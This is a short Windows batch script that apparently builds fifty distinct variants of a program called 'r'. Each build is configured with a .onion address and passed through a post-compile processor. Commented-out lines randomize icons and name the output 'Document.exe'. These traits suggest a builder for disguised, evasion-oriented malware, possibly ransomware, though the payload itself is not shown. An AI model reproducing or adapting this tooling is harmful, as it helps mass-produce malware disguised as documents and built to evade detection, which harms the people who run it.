

rem run this script from developer command promt for VS2015

cd /D "%~dp0"

mkdir bin_r

FOR /L %%G IN (1,1,50) DO ( 
"%~dp0bin\r_config.exe" -m -n -o -h -y -b LANG_UKRAINIAN -k 6000 -u "my_onion_site.onion" "%~dp0r"
rem "%~dp0bin\r_icon_randomizer.exe" -r 10 "%~dp0r\Icon1.ico" "%~dp0r\11.ico"
echo %%G
rem del "%~dp0bin_r\Document.exe"
call "%~dp0r\buid_r.bat" "%~dp0bin_r\%%G.exe"

"%~dp0bin\r_after_compile.exe" "%~dp0bin_r\%%G.exe" "%~dp0bin_r\%%G.exe"

rem "%~dp0r\buid_r.bat" "%~dp0bin_r\Document.exe"
rem "%~dp0bin\r_after_compile.exe" "%~dp0bin_r\Document.exe" "%~dp0bin_r\Document.exe"

rem powershell "Add-Type -A System.IO.Compression.FileSystem; [IO.Compression.ZipFile]::CreateFromDirectory('%~dp0bin_r','%~dp0zip_r\%%G.zip')"

)


